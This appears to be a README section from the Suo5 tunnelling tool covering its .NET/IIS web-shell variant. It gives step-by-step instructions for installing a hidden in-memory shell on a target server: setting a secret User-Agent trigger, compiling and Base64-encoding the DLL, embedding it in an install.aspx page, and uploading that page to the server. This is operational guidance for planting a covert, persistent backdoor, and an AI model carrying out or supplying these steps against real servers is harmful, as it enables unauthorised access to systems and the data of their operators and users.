# .NET

Environment requirement: .NET Framework >= 2.0

| Middleware | Auto-detect | Full-duplex | Half-duplex | Short-connection |
|:-----------|:-----------:|:-----------:|:-----------:|:----------------:|
| IIS (6+)   |      ✓      |      ✗      |      ✓      |        ✓         |

## Required Reading Before Use

The script contains logic to adjust the server thread pool — it will be increased to at least 256. **If the number of concurrent connections exceeds this value, requests will become very slow.** This is related to the IIS request model. If you need higher concurrency, increase this value accordingly.

## Memory Shell

Refer to the [SharpMemshell](https://github.com/A-D-Team/SharpMemshell/blob/main/VirtualPath/memshell.cs) project to easily convert Suo5 into a memory shell for execution.

The `Suo5VirtualPath.cs` file in the current directory is a reference implementation. **Before using it, you must change `if (false)` on line 242 to your own condition logic**, otherwise the handler will never be triggered. For example:

```
if (httpContext.Request.Headers.Get("User-Agent") == "MyCustomAgent")
```

Then, when using Suo5, add a custom request header `User-Agent: MyCustomAgent` to trigger the memory shell logic.

### Compiling and Using

Compile `Suo5VirtualPath.cs` into a DLL:

```
C:\Windows\Microsoft.NET\Framework64\v2.0.50727\csc.exe /t:library Suo5VirtualPath.cs
```

Convert the DLL to Base64:

```
powershell -NoProfile -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes('Suo5VirtualPath.dll'))" > Suo5VirtualPath.b64
```

Replace the `%%base64%%` placeholder in the file below with the Base64 content generated in the previous step:

```
https://github.com/A-D-Team/SharpMemshell/blob/main/VirtualPath/install.aspx
```

Upload that file to the target server and access `install.aspx` to install the memory shell. Subsequent requests to any `.aspx` file in the current directory will trigger the memory shell logic.
